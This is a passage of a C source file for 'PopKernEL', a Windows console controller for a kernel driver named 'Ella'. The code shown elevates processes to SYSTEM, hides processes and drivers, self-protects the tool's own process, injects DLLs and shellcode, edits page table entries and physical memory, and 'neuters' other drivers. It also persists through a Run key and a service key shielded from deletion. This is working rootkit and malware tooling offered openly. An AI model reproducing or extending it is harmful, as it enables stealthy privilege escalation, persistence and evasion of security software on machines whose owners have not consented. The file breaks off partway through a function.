#define _CRT_SECURE_NO_WARNINGS

// WIN32_LEAN_AND_MEAN must be defined BEFORE the first windows.h.
#define WIN32_LEAN_AND_MEAN
#define WIN32_NO_STATUS          // suppress winnt.h's partial STATUS_* set
#include <windows.h>
#undef WIN32_NO_STATUS
#include <winternl.h>
#include <ntstatus.h>            // full STATUS_* set, no redefinitions

#include <tlhelp32.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <wchar.h>
#include <sddl.h>
#include <winsvc.h>
#include <winioctl.h>            // CTL_CODE
#include <ctype.h>
#include <conio.h>
#include <shellapi.h>
#include <wtsapi32.h>

#include <ellashared.h>          // AFTER winternl.h / ntstatus.h


#pragma comment(lib, "advapi32.lib")
#pragma comment(lib, "shell32.lib")
#pragma comment(lib, "wtsapi32.lib")

#pragma pack(push, 1)
typedef struct _HYPERVISOR_INFO {
    ULONG Present;
    CHAR  Vendor[13];
} HYPERVISOR_INFO, * PHYPERVISOR_INFO;

#define STATIC_ASSERT(cond, msg) typedef char static_assert_##msg[(cond) ? 1 : -1]

#pragma message("PTE_REQ     = " _CRT_STRINGIZE(sizeof(PTE_REQ)))
#pragma message("PTE_RES     = " _CRT_STRINGIZE(sizeof(PTE_RES)))
#pragma message("MOD_REQ     = " _CRT_STRINGIZE(sizeof(MOD_REQ)))
#pragma message("MOD_RES     = " _CRT_STRINGIZE(sizeof(MOD_RES)))
#pragma message("VAD_ENTRY   = " _CRT_STRINGIZE(sizeof(VAD_ENTRY)))
#pragma message("VAD_MAP_RES = " _CRT_STRINGIZE(sizeof(VAD_MAP_RES)))
#pragma message("HIDE_DRV_REQ= " _CRT_STRINGIZE(sizeof(HIDE_DRV_REQ)))
#pragma message("MEM_REQ     = " _CRT_STRINGIZE(sizeof(MEM_REQ)))

#define DRIVER_SVC     "Ella"
#define DRIVER_DEVICE  "\\\\.\\Ella"
#define TEMP_DIR       "C:\\ProgramData\\Ella"
#define DUMP_DIR_W     L"C:\\ProgramData\\Dumps"
#define MAX_DLLS       5
#define MAX_BOOT_ENTRIES 10
#define BOOT_NAME_LEN 64

#define BOOT_ACT_PROTECT     0x001
#define BOOT_ACT_UNPROTECT   0x002
#define BOOT_ACT_SUSPEND     0x004
#define BOOT_ACT_RESUME      0x008
#define BOOT_ACT_KILL        0x010
#define BOOT_ACT_HIDE        0x020
#define BOOT_ACT_UNHIDE      0x040
#define BOOT_ACT_ELEVATE     0x080
#define BOOT_ACT_DELEVATE    0x100
#define BOOT_ACT_DENY        0x200
#define BOOT_ACT_ALLOW       0x400
#define BOOT_ACT_DRV_LOAD    0x800
#define BOOT_ACT_DRV_UNLOAD  0x1000
#define BOOT_ACT_DRV_NEUTER  0x2000

#define PFLAG_HIDDEN     0x01
#define PFLAG_PROTECTED  0x02
#define PFLAG_SUSPENDED  0x04
#define PFLAG_ELEVATED   0x08
#define HV_BUF_SIZE 20   /* must match the driver's literal */






#define DRV_NAME_LEN 128
#define DRV_PATH_LEN 260
#define ELLA_MEM_MAX 0x100000
#define PROC_NAME_LEN 16
#define DENY_NAME_LEN 260
#define ELLA_SELF_PROTECT_VALUE 0x72

static HANDLE g_driverDev;
static BOOL EllaOpen(void);
static void EllaClose(void);
static char ReadChar(void);

void DriversHide(void);

typedef struct _DRV_ENTRY {
    WCHAR   ServiceName[DRV_NAME_LEN];
    WCHAR   ImagePath[DRV_PATH_LEN];
    ULONG   Type;
    ULONG   Start;
    ULONG   State;
    BOOLEAN Loaded;
    BOOLEAN Neutered;
    UCHAR   Pad[2];
} DRV_ENTRY, * PDRV_ENTRY;

typedef struct _DRV_LIST_HDR {
    ULONG     Count;
    ULONG     Pad;
    DRV_ENTRY Entries[1];
} DRV_LIST_HDR, * PDRV_LIST_HDR;

typedef struct _DRV_REQ {
    WCHAR Name[DRV_NAME_LEN];
    WCHAR Path[DRV_PATH_LEN];
    ULONG Flags;
    ULONG Pad;
} DRV_REQ, * PDRV_REQ;



typedef struct _PROC_ENTRY {
    HANDLE     Pid;
    HANDLE     ParentPid;
    LONGLONG   CreateTime;
    ULONG      Flags;
    ULONG      ThreadCount;
    ULONG      WorkingSetBytes;
    CHAR       ImageName[PROC_NAME_LEN];
    UCHAR      Pad[3];
} PROC_ENTRY, * PPROC_ENTRY;

typedef struct _PROC_LIST_HDR {
    ULONG      Count;
    ULONG      Pad;
    PROC_ENTRY Entries[1];
} PROC_LIST_HDR, * PPROC_LIST_HDR;

typedef struct _BOOT_ENTRY {
    WCHAR   Name[BOOT_NAME_LEN];
    ULONG   Actions;
    UCHAR   ProtectValue;
    UCHAR   Pad[3];
    WCHAR   DrvPath[DRV_PATH_LEN];
} BOOT_ENTRY, * PBOOT_ENTRY;




typedef struct { HANDLE Pid; UCHAR Value; UCHAR Force; UCHAR Pad[6]; } PROC_REQ;
typedef struct { HANDLE Pid; ULONG RegionCount; ULONG Pad; WCHAR OutPath[260]; } DUMP_REQ;
typedef struct { ULONG_PTR Base; SIZE_T Size; } REGION_RANGE;
typedef struct { ULONG Count; ULONG Pad; BOOLEAN UserModified; UCHAR Pad2[3]; BOOT_ENTRY Entries[MAX_BOOT_ENTRIES]; } BOOT_CONFIG;
typedef struct { HANDLE Pid; WCHAR DllPath[260]; } INJECT_REQ;
typedef struct { WCHAR Path[DENY_NAME_LEN]; ULONG Action; } DENY_REQ;

typedef struct { HANDLE Pid; ULONG CodeLen; ULONG Pad; } SHELLCODE_REQ;
typedef struct { ULONG CodeLen; ULONG Flags; HANDLE Pid; ULONG Pad; } KEXEC_REQ;

typedef enum { ARCH_UNKNOWN = 0, ARCH_X86 = 1, ARCH_X64 = 2, ARCH_ARM64 = 3 } ARCH;

typedef enum {
    ACTION_NONE = 0,
    ACTION_RWX, ACTION_RX, ACTION_RW, ACTION_R, ACTION_X, ACTION_NONE_ACCESS,
    ACTION_MAKE_WRITABLE, ACTION_MAKE_READONLY,
    ACTION_MAKE_EXECUTABLE, ACTION_MAKE_NX,
    ACTION_MAKE_PRESENT, ACTION_MAKE_NOT_PRESENT
} PTE_ACTION;

static UINT32 ActionToFlags(PTE_ACTION a) {
    switch (a) {
    case ACTION_MAKE_PRESENT:      return PTE_EDIT_PRESENT;
    case ACTION_MAKE_NOT_PRESENT:  return PTE_EDIT_PRESENT | PTE_EDIT_CLEAR;
    case ACTION_MAKE_WRITABLE:     return PTE_EDIT_WRITE;
    case ACTION_MAKE_READONLY:     return PTE_EDIT_WRITE | PTE_EDIT_CLEAR;
    case ACTION_MAKE_EXECUTABLE:   return PTE_EDIT_NX | PTE_EDIT_CLEAR;
    case ACTION_MAKE_NX:           return PTE_EDIT_NX;
    case ACTION_RWX:
        return PTE_EDIT_PRESENT | PTE_EDIT_WRITE | PTE_EDIT_USER |
            (PTE_EDIT_NX | PTE_EDIT_CLEAR);
    case ACTION_RX:
        return PTE_EDIT_PRESENT | PTE_EDIT_USER |
            (PTE_EDIT_WRITE | PTE_EDIT_CLEAR) |
            (PTE_EDIT_NX | PTE_EDIT_CLEAR);
    case ACTION_RW:
        return PTE_EDIT_PRESENT | PTE_EDIT_WRITE | PTE_EDIT_USER | PTE_EDIT_NX;
    case ACTION_R:
        return PTE_EDIT_PRESENT | PTE_EDIT_USER |
            (PTE_EDIT_WRITE | PTE_EDIT_CLEAR) | PTE_EDIT_NX;
    case ACTION_X:
        return PTE_EDIT_PRESENT | PTE_EDIT_USER |
            (PTE_EDIT_WRITE | PTE_EDIT_CLEAR) |
            (PTE_EDIT_NX | PTE_EDIT_CLEAR);
    case ACTION_NONE_ACCESS:
        return PTE_EDIT_PRESENT | PTE_EDIT_CLEAR;
    default: return 0;
    }
}

static const char* ActionToStr(PTE_ACTION a) {
    switch (a) {
    case ACTION_RWX: return "RWX";  case ACTION_RX: return "R-X";
    case ACTION_RW:  return "RW-";  case ACTION_R:  return "R--";
    case ACTION_X:   return "--X";  case ACTION_NONE_ACCESS: return "---";
    case ACTION_MAKE_WRITABLE:    return "make writable";
    case ACTION_MAKE_READONLY:    return "make read-only";
    case ACTION_MAKE_EXECUTABLE:  return "make executable";
    case ACTION_MAKE_NX:          return "make NX";
    case ACTION_MAKE_PRESENT:     return "make present";
    case ACTION_MAKE_NOT_PRESENT: return "make not-present";
    default: return "?";
    }
}

static void PrintPteState(const char* label, const PTE_RES* r) {
    printf("  %s\n", label);
    if (!NT_SUCCESS(r->Status)) {
        printf("    [-] walk failed: 0x%08X\n", r->Status);
        return;
    }
    printf("    PTE value : 0x%016llX   (%s)\n",
        (unsigned long long)r->PteValue,
        r->IsLargePage ? "LARGE PAGE (PDE)" : "4KB PTE");
    printf("    Physical  : 0x%016llX\n",
        (unsigned long long)r->PhysicalAddress);
    printf("    Flags     : %s%s%s%s\n",
        (r->PteValue & 1) ? "Present " : "NotPresent ",
        (r->PteValue & 2) ? "Writable " : "ReadOnly ",
        (r->PteValue & 4) ? "User " : "Supervisor ",
        (r->PteValue & (1ULL << 63)) ? "NX" : "Executable");
    if (r->PteAddress >= 0xFFFF800000000000ULL)
        printf("    PTE VA    : 0x%016llX (virtual)\n",
            (unsigned long long)r->PteAddress);
    else
        printf("    PTE PA    : 0x%016llX (physical, MmMapIoSpaceEx write)\n",
            (unsigned long long)r->PteAddress);
}

typedef LONG NTSTATUS;
#define NT_SUCCESS(s) (((NTSTATUS)(s)) >= 0)

typedef NTSTATUS(NTAPI* pNtCreateThreadEx)(
    PHANDLE, ACCESS_MASK, PVOID, HANDLE, PVOID, PVOID,
    ULONG, SIZE_T, SIZE_T, SIZE_T, PVOID);

#ifndef THREAD_CREATE_FLAGS_HIDE_FROM_DEBUGGER
#define THREAD_CREATE_FLAGS_HIDE_FROM_DEBUGGER 0x00000004
#endif




/* ================================================================ */
/* Forward declarations                                            */
/* ================================================================ */
static BOOL EnablePrivilege(LPCWSTR privName);
static DWORD FindSystemProcessPid(LPCWSTR exeName);
static char ReadChar(void);
static unsigned long long ReadULLHex(const char* prompt, unsigned long long def);
static ARCH GetPeArchFromFile(const char* path);
static ARCH GetProcessArch(HANDLE hProcess);
static const char* ArchName(ARCH a);
static void ReadLine(char* b, size_t n);
static void TrimStr(char* s);
BOOL IsSystemToken(void);
BOOL ElevateSelfToSystem(void);
DWORD WINAPI AutoProtectorThread(LPVOID p);
BOOL OpenDriverDevice(void);
BOOL EnsureDriverReady(void);
BOOL CheckInstallPath(void);
int  CleanMode(void);
static BOOL KernelProcCtrl(HANDLE Pid, DWORD Ioctl);
BOOL SetProcessProtection(DWORD pid, UCHAR v);
BOOL GetProtectionByte(DWORD pid, UCHAR* out);
ULONG GetProcessFlags(DWORD pid);
BOOL HideProcess(DWORD pid);
BOOL UnhideProcess(DWORD pid);
BOOL ElevateProcess(DWORD pid);
BOOL DeElevateProcess(DWORD pid);
BOOL SuspendProcessK(DWORD pid);
BOOL ResumeProcessK(DWORD pid);
BOOL KillProcessK(DWORD pid);
BOOL SetDenyPath(const wchar_t* ntSuffix, BOOL add);
BOOL ClearDenyList(void);
static void LogToggle(void);
int DiscoverDLLs(void);
void GetProcessName(DWORD pid, wchar_t* out, size_t n);
DWORD FindPidByName(const wchar_t* name);
int FindPidsByName(const wchar_t* name, struct TARGET_LIST* out);
DWORD ResolveProcess(const char* in);
static BOOL DosPathToNtSuffix(const wchar_t* dosPath, wchar_t* out, size_t outCch);
void SpawnShell(BOOL elevate);
void LaunchProcessMenu(void);
void DriversList(void);
void DriversLoad(void);
void DriversUnload(void);
void DriversNeuter(void);

static BOOLEAN EllaMemRead(HANDLE Pid, ULONG_PTR Address, PVOID Out, ULONG Size);
static BOOLEAN EllaMemWrite(HANDLE Pid, ULONG_PTR Address, const void* In, ULONG Size);
static BOOLEAN EllaMemReadEx(HANDLE Pid, ULONG_PTR Address, PVOID Out, SIZE_T Total);
static BOOLEAN EllaMemWriteEx(HANDLE Pid, ULONG_PTR Address, const void* In, SIZE_T Total);
BOOL InjectShellcodeUser(DWORD pid, const char* binPath);
BOOL KernelExecShellcode(const char* binPath, DWORD attachPid);
HANDLE g_driverDev = INVALID_HANDLE_VALUE;

static const char* ProtStr(ULONG p) {
    switch (p & 0xFF) {
    case PAGE_NOACCESS:          return "NA";
    case PAGE_READONLY:          return "R";
    case PAGE_READWRITE:         return "RW";
    case PAGE_WRITECOPY:         return "WC";
    case PAGE_EXECUTE:           return "X";
    case PAGE_EXECUTE_READ:      return "RX";
    case PAGE_EXECUTE_READWRITE: return "RWX";
    case PAGE_EXECUTE_WRITECOPY: return "XWC";
    default:                     return "?";
    }
}

/* forward decls so ordering doesn't matter below */
static BOOL EllaOpen(void);
static void EllaClose(void);
static char ReadChar(void);
static void ReadLine(char*, size_t);
static void TrimStr(char*);
static unsigned long long ReadULLHex(const char*, unsigned long long);
static const char* ProtStr(ULONG);

static int  CheckHvci(void);
static BOOL ConfirmPteWriteAllowed(const char*);

static int  FindProcessesByName(const char*, DWORD*, int);
static BOOL PickProcess(DWORD*);
static BOOL PickAddressFromVad(HANDLE, DWORD, ULONG_PTR*, ULONG*, SIZE_T*);
static void PrintPteState(const char*, const PTE_RES*);

static void PteEditFlow(HANDLE);
static void PteBatchFlow(HANDLE);
static void PhysReadFlow(HANDLE);
static void PhysWriteFlow(HANDLE);
static void Cr4ToggleFlow(HANDLE);

static void DriversMenu(void);
static void RWXMenu(void);
static void DriversHide(void);
static PPROC_LIST_HDR EllaProcList(ULONG* pBytes);
void ProcessViewerMenu(void);
static BOOLEAN ValidateBootEntry(const BOOT_ENTRY* e);
BOOL LoadBootConfig(BOOT_CONFIG* c);
BOOL SaveBootConfig(BOOT_CONFIG* c);
BOOL ApplyBootConfigNow(void);
BOOL ResetBootConfig(void);
void PrintBootActions(ULONG a);
void BootConfigMenu(void);
void ProtectionMenu(void);
void ElevateMenu(void);
void LogsMenu(void);
void MainMenu(void);
void DenyMenu(void);
static BOOL EnableDebugPriv(void);
static LPTHREAD_START_ROUTINE ResolveRemoteLoadLibraryW(DWORD pid);
static BOOL InjectUserMode(DWORD pid, const wchar_t* dll);
static BOOL InjectViaKernel(DWORD pid, const char* dll);
BOOL InjectDLLs(DWORD pid, int idx);
BOOL DumpProcess(DWORD pid);
BOOL Uninstall(void);
static BOOL TryElevateSelf(void);
static BOOL TryHideSelf(void);
int ClearLogMode(void);
int DeleteLogMode(void);
int LogStatusMode(void);

/* New: multi-target infrastructure + merged process menu */
typedef struct { DWORD pid; wchar_t name[MAX_PATH]; } TARGET;
typedef struct TARGET_LIST { TARGET* v; size_t n, cap; } TARGET_LIST;
typedef BOOL(*TargetActionFn)(DWORD pid, const wchar_t* name, void* ctx);

static void TL_Init(TARGET_LIST* l);
static void TL_Free(TARGET_LIST* l);
static BOOL TL_Has(const TARGET_LIST* l, DWORD pid);
static BOOL TL_Add(TARGET_LIST* l, DWORD pid, const wchar_t* name);
static int  ParseTargets(const char* in, TARGET_LIST* out);
static int  CollectAllProcesses(TARGET_LIST* out);
static void ForEachTarget(const TARGET_LIST* l, TargetActionFn fn, void* ctx, const char* verb);
static BOOL TargetSetPrompt(TARGET_LIST* out);

/* Callbacks used by ForEachTarget */
static BOOL KillCb(DWORD pid, const wchar_t* nm, void* c);
static BOOL SuspendCb(DWORD pid, const wchar_t* nm, void* c);
static BOOL ResumeCb(DWORD pid, const wchar_t* nm, void* c);
static BOOL HideCb(DWORD pid, const wchar_t* nm, void* c);
static BOOL UnhideCb(DWORD pid, const wchar_t* nm, void* c);
static BOOL ElevateCb(DWORD pid, const wchar_t* nm, void* c);
static BOOL DeElevateCb(DWORD pid, const wchar_t* nm, void* c);
static BOOL DumpCb(DWORD pid, const wchar_t* nm, void* c);
typedef struct { UCHAR prot; } ProtCtx;
static BOOL ProtectCb(DWORD pid, const wchar_t* nm, void* c);
typedef struct { int idx; } InjectCtx;
static BOOL InjectCb(DWORD pid, const wchar_t* nm, void* c);
typedef struct { const char* binPath; } ShellcodeCtx;
static BOOL ShellcodeUserCb(DWORD pid, const wchar_t* nm, void* c);

void ProcessMenu(void);

static char g_dlls[MAX_DLLS][MAX_PATH];
static int g_dllCount = 0;
static HANDLE g_stopEvent = NULL;
static BOOLEAN g_cachedIsSystem = FALSE, g_cachedIsSystemValid = FALSE;
static BOOL g_LogToFile = FALSE;

/* ================================================================ */
/* Input helpers                                                   */
/* ================================================================ */
static char ReadChar(void) {
    char line[64];
    if (!fgets(line, sizeof(line), stdin)) return 0;
    for (int i = 0; line[i]; i++) {
        if (line[i] == '\n' || line[i] == '\r') continue;
        if (line[i] == ' ' || line[i] == '\t') continue;
        return line[i];
    }
    return 0;
}
static unsigned long long ReadULLHex(const char* prompt, unsigned long long def) {
    char line[64];
    printf("%s", prompt);
    if (!fgets(line, sizeof(line), stdin)) return def;
    char* end = NULL;
    unsigned long long v = strtoull(line, &end, 16);
    if (end == line) return def;
    return v;
}
static void ReadLine(char* b, size_t n) {
    if (!fgets(b, (int)n, stdin)) { b[0] = 0; return; }
    size_t i = strlen(b);
    while (i > 0 && (b[i - 1] == '\n' || b[i - 1] == '\r')) b[--i] = 0;
}
static void TrimStr(char* s) {
    char* p = s;
    while (*p == ' ' || *p == '\t') p++;
    if (p != s) memmove(s, p, strlen(p) + 1);
    size_t i = strlen(s);
    while (i > 0 && (s[i - 1] == ' ' || s[i - 1] == '\t')) s[--i] = 0;
}

/* ================================================================ */
/* Misc helpers                                                    */
/* ================================================================ */
static ARCH GetPeArchFromFile(const char* path) {
    HANDLE h = CreateFileA(path, GENERIC_READ, FILE_SHARE_READ, NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (h == INVALID_HANDLE_VALUE) return ARCH_UNKNOWN;
    IMAGE_DOS_HEADER dos; DWORD rd = 0;
    if (!ReadFile(h, &dos, sizeof(dos), &rd, NULL) || rd != sizeof(dos) || dos.e_magic != IMAGE_DOS_SIGNATURE) { CloseHandle(h); return ARCH_UNKNOWN; }
    if (SetFilePointer(h, dos.e_lfanew, NULL, FILE_BEGIN) == INVALID_SET_FILE_POINTER) { CloseHandle(h); return ARCH_UNKNOWN; }
    DWORD sig = 0;
    if (!ReadFile(h, &sig, sizeof(sig), &rd, NULL) || sig != IMAGE_NT_SIGNATURE) { CloseHandle(h); return ARCH_UNKNOWN; }
    IMAGE_FILE_HEADER fh;
    if (!ReadFile(h, &fh, sizeof(fh), &rd, NULL) || rd != sizeof(fh)) { CloseHandle(h); return ARCH_UNKNOWN; }
    CloseHandle(h);
    switch (fh.Machine) {
    case IMAGE_FILE_MACHINE_I386:  return ARCH_X86;
    case IMAGE_FILE_MACHINE_AMD64: return ARCH_X64;
    case IMAGE_FILE_MACHINE_ARM64: return ARCH_ARM64;
    default: return ARCH_UNKNOWN;
    }
}
static ARCH GetProcessArch(HANDLE hProcess) {
#if defined(_M_X64) || defined(__x86_64__)
    BOOL wow = FALSE;
    if (IsWow64Process(hProcess, &wow)) return wow ? ARCH_X86 : ARCH_X64;
    return ARCH_X64;
#else
    return ARCH_X86;
#endif
}
static const char* ArchName(ARCH a) {
    switch (a) {
    case ARCH_X86: return "x86";
    case ARCH_X64: return "x64";
    case ARCH_ARM64: return "arm64";
    default: return "?";
    }
}

BOOL IsSystemToken(void) {
    if (g_cachedIsSystemValid) return g_cachedIsSystem;
    HANDLE h;
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &h)) return FALSE;
    DWORD len = 0;
    GetTokenInformation(h, TokenUser, NULL, 0, &len);
    if (GetLastError() != ERROR_INSUFFICIENT_BUFFER || len == 0) { CloseHandle(h); return FALSE; }
    PTOKEN_USER u = (PTOKEN_USER)malloc(len);
    if (!u) { CloseHandle(h); return FALSE; }
    BOOL sys = FALSE;
    if (GetTokenInformation(h, TokenUser, u, len, &len)) {
        WCHAR* s = NULL;
        if (ConvertSidToStringSidW(u->User.Sid, &s)) {
            sys = (wcscmp(s, L"S-1-5-18") == 0);
            LocalFree(s);
        }
    }
    free(u); CloseHandle(h);
    g_cachedIsSystem = sys; g_cachedIsSystemValid = TRUE;
    return sys;
}
BOOL ElevateSelfToSystem(void) {
    if (g_driverDev == INVALID_HANDLE_VALUE) return FALSE;
    PROC_REQ r = { (HANDLE)(ULONG_PTR)GetCurrentProcessId(), 0, 0,{ 0 } };
    DWORD ret = 0;
    return DeviceIoControl(g_driverDev, IOCTL_ELEVATE_PROCESS, &r, sizeof(r), NULL, 0, &ret, NULL);
}
DWORD WINAPI AutoProtectorThread(LPVOID p) {
    UNREFERENCED_PARAMETER(p);
    while (WaitForSingleObject(g_stopEvent, 2000) == WAIT_TIMEOUT) {
        if (g_driverDev == INVALID_HANDLE_VALUE) continue;
        if (!IsSystemToken()) { if (ElevateSelfToSystem()) g_cachedIsSystemValid = FALSE; }
        PROC_REQ r = { (HANDLE)(ULONG_PTR)GetCurrentProcessId(), ELLA_SELF_PROTECT_VALUE, 0,{ 0 } };
        DeviceIoControl(g_driverDev, IOCTL_SET_PROTECTION, &r, sizeof(r), NULL, 0, NULL, NULL);
    }
    return 0;
}

BOOL OpenDriverDevice(void) {
    g_driverDev = CreateFileA(DRIVER_DEVICE, GENERIC_READ | GENERIC_WRITE, 0, NULL, OPEN_EXISTING, 0, NULL);
    return g_driverDev != INVALID_HANDLE_VALUE;
}
BOOL EnsureDriverReady(void) {
    if (OpenDriverDevice()) { printf("[+] Driver loaded.\n"); return TRUE; }
    SC_HANDLE scm = OpenSCManagerA(NULL, NULL, SC_MANAGER_CONNECT);
    if (!scm) return FALSE;
    SC_HANDLE svc = OpenServiceA(scm, DRIVER_SVC, SERVICE_START | SERVICE_QUERY_STATUS);
    if (!svc) { printf("[!] Service '%s' not installed.\n", DRIVER_SVC); CloseServiceHandle(scm); return FALSE; }
    SERVICE_STATUS ss = { 0 };
    QueryServiceStatus(svc, &ss);
    if (ss.dwCurrentState != SERVICE_RUNNING) {
        if (!StartServiceA(svc, 0, NULL)) {
            DWORD e = GetLastError();
            if (e != ERROR_SERVICE_ALREADY_RUNNING) {
                printf("[-] StartService: %lu\n", e);
                CloseServiceHandle(svc); CloseServiceHandle(scm); return FALSE;
            }
        }
        Sleep(500);
    }
    CloseServiceHandle(svc); CloseServiceHandle(scm);
    return OpenDriverDevice();
}
BOOL CheckInstallPath(void) {
    wchar_t expected[MAX_PATH], self[MAX_PATH];
    if (swprintf_s(expected, MAX_PATH, L"C:\\ProgramData\\Ella\\PopKernEL.exe") < 0) return TRUE;
    if (!GetModuleFileNameW(NULL, self, MAX_PATH)) return TRUE;
    if (_wcsicmp(self, expected) == 0) { printf("[+] Running from ProgramData\\Ella.\n"); return TRUE; }
    HANDLE hToken = NULL; BOOL elevated = FALSE;
    if (OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &hToken)) {
        TOKEN_ELEVATION te = { 0 }; DWORD rl = 0;
        if (GetTokenInformation(hToken, TokenElevation, &te, sizeof(te), &rl))
            elevated = te.TokenIsElevated;
        CloseHandle(hToken);
    }
    if (elevated) { printf("[*] Not at %ls but elevated; continuing.\n", expected); return TRUE; }
    printf("[!] PopKernEL.exe must be at %ls, or run elevated.\n", expected);
    printf("    Current: %ls\n", self);
    return FALSE;
}

int CleanMode(void) {
    printf("=== Ella clean ===\n");

    /* 1. Open the driver. */
    HANDLE h = CreateFileA(DRIVER_DEVICE, GENERIC_READ | GENERIC_WRITE,
        0, NULL, OPEN_EXISTING, 0, NULL);
    if (h == INVALID_HANDLE_VALUE) {
        printf("[!] Could not open driver: %lu\n", GetLastError());
        printf("    Is Ella.sys loaded?\n");
        return 1;
    }

    /* 2. Ask the driver to delete the Ella service registry key.
          The driver does this internally under BeginInternalRegOp/EndInternalRegOp,
          which lets RegistryProtectCallback permit it. This is the ONLY path
          that can delete the key, because the ACL and callback deny everything
          else. */
    DWORD ret = 0;
    if (DeviceIoControl(h, IOCTL_CLEAN_ELLA_SERVICE, NULL, 0, NULL, 0, &ret, NULL)) {
        printf("[+] Ella service key removed.\n");
    }
    else {
        printf("[!] -clean has been removed in production builds %lu\n", GetLastError());


        CloseHandle(h);
        return 1;
    }

    /* 3. Disable protection (optional - only if it's not already disabled
          by the driver's IOCTL_CLEAN_ELLA_SERVICE handler). The new IOCTL
          should set g_ProtectionDisabled = TRUE internally after deleting
          the key, so this may be redundant. Uncomment if you want the
          protection to be explicitly disabled while the driver is unloadable. */
          /* DeviceIoControl(h, IOCTL_DISABLE_PROTECTION, NULL, 0, NULL, 0, &ret, NULL); */

    CloseHandle(h);

    /* 4. Delete the Run key value (unchanged - this is a user-mode Run key,
          not the Ella service key, so it's not protected). */
    HKEY k = NULL;
    if (RegOpenKeyExW(HKEY_LOCAL_MACHINE,
        L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run",
        0, KEY_SET_VALUE | KEY_WOW64_64KEY, &k) == ERROR_SUCCESS) {
        RegDeleteValueW(k, L"PopKernEL");
        RegCloseKey(k);
        printf("[+] Run key value removed.\n");
    }

    /* 5. The Ella service is already gone (deleted via IOCTL).
          Deleting the .sys file and .boot file requires a reboot because
          the .sys is still loaded. Schedule them for deletion. */
    wchar_t sys[MAX_PATH], path[MAX_PATH];
    if (GetSystemDirectoryW(sys, MAX_PATH)) {
        swprintf_s(path, MAX_PATH, L"%ls\\drivers\\Ella.sys", sys);
        if (!DeleteFileW(path)) {
            MoveFileExW(path, NULL, MOVEFILE_DELAY_UNTIL_REBOOT);
            printf("[i] Ella.sys scheduled for deletion at reboot.\n");
        }
        else {
            printf("[+] Ella.sys removed.\n");
        }

        swprintf_s(path, MAX_PATH, L"%ls\\Ella.boot", sys);
        if (DeleteFileW(path)) printf("[+] Ella.boot removed.\n");
    }

    printf("=== Clean complete (reboot to unload Ella) ===\n");
    return 0;
}

static BOOL QueryHypervisor(HYPERVISOR_INFO* out) {
    BYTE buf[HV_BUF_SIZE] = { 0 };
    DWORD ret = 0;

    if (!DeviceIoControl(g_driverDev, IOCTL_GET_HYPERVISOR_STATUS,
        NULL, 0, buf, HV_BUF_SIZE, &ret, NULL))
        return FALSE;
    if (ret < HV_BUF_SIZE)
        return FALSE;

    out->Present = *(ULONG*)&buf[0];
    memcpy(out->Vendor, &buf[4], 13);
    out->Vendor[12] = '\0';
    return TRUE;
}

BOOL SuspendCb(DWORD pid, const wchar_t* name, void* ctx);
BOOL ResumeCb(DWORD pid, const wchar_t* name, void* ctx);
BOOL KillCb(DWORD pid, const wchar_t* name, void* ctx);
BOOL HideCb(DWORD pid, const wchar_t* name, void* ctx);
BOOL UnhideCb(DWORD pid, const wchar_t* name, void* ctx);
BOOL ElevateCb(DWORD pid, const wchar_t* name, void* ctx);
BOOL DeElevateCb(DWORD pid, const wchar_t* name, void* ctx);
BOOL ProtectCb(DWORD pid, const wchar_t* name, void* ctx);
BOOL DumpCb(DWORD pid, const wchar_t* name, void* ctx);
BOOL InjectCb(DWORD pid, const wchar_t* name, void* ctx);

static BOOL KernelProcCtrl(HANDLE Pid, DWORD Ioctl) {
    if (g_driverDev == INVALID_HANDLE_VALUE) return FALSE;
    PROC_REQ r = { Pid, 0, 0,{ 0 } }; DWORD ret = 0;
    return DeviceIoControl(g_driverDev, Ioctl, &r, sizeof(r), NULL, 0, &ret, NULL);
}
BOOL SetProcessProtection(DWORD pid, UCHAR v) {
    if (g_driverDev == INVALID_HANDLE_VALUE) return FALSE;
    PROC_REQ r = { (HANDLE)(ULONG_PTR)pid, v, 0,{ 0 } }; DWORD ret = 0;
    return DeviceIoControl(g_driverDev, IOCTL_SET_PROTECTION, &r, sizeof(r), NULL, 0, &ret, NULL);
}
BOOL GetProtectionByte(DWORD pid, UCHAR* out) {
    if (!out) return FALSE; *out = 0;
    if (g_driverDev == INVALID_HANDLE_VALUE) return FALSE;
    PROC_REQ r = { (HANDLE)(ULONG_PTR)pid, 0, 0,{ 0 } };
    DWORD ret = 0; UCHAR v = 0;
    if (DeviceIoControl(g_driverDev, IOCTL_GET_PROTECTION, &r, sizeof(r), &v, sizeof(v), &ret, NULL)) { *out = v; return TRUE; }
    return FALSE;
}
ULONG GetProcessFlags(DWORD pid) {
    if (g_driverDev == INVALID_HANDLE_VALUE) return 0;
    PROC_REQ r = { (HANDLE)(ULONG_PTR)pid, 0, 0,{ 0 } };
    ULONG flags = 0; DWORD ret = 0;
    if (DeviceIoControl(g_driverDev, IOCTL_GET_PROCESS_FLAGS, &r, sizeof(r), &flags, sizeof(flags), &ret, NULL)) return flags;
    return 0;
}
BOOL HideProcess(DWORD pid) { return KernelProcCtrl((HANDLE)(ULONG_PTR)pid, IOCTL_HIDE_PROCESS); }
BOOL UnhideProcess(DWORD pid) { return KernelProcCtrl((HANDLE)(ULONG_PTR)pid, IOCTL_UNHIDE_PROCESS); }
BOOL ElevateProcess(DWORD pid) { return KernelProcCtrl((HANDLE)(ULONG_PTR)pid, IOCTL_ELEVATE_PROCESS); }
BOOL DeElevateProcess(DWORD pid) { return KernelProcCtrl((HANDLE)(ULONG_PTR)pid, IOCTL_DELEVATE_PROCESS); }
BOOL SuspendProcessK(DWORD pid) { return KernelProcCtrl((HANDLE)(ULONG_PTR)pid, IOCTL_SUSPEND_KERNEL); }
BOOL ResumeProcessK(DWORD pid) { return KernelProcCtrl((HANDLE)(ULONG_PTR)pid, IOCTL_RESUME_KERNEL); }
BOOL KillProcessK(DWORD pid) { return KernelProcCtrl((HANDLE)(ULONG_PTR)pid, IOCTL_KILL_KERNEL); }
BOOL SetDenyPath(const wchar_t* ntSuffix, BOOL add) {
    if (g_driverDev == INVALID_HANDLE_VALUE) return FALSE;
    if (!ntSuffix || ntSuffix[0] != L'\\') return FALSE;
    if (wcsstr(ntSuffix, L"..")) return FALSE;
    DENY_REQ r = { 0 };
    wcsncpy_s(r.Path, DENY_NAME_LEN, ntSuffix, _TRUNCATE);
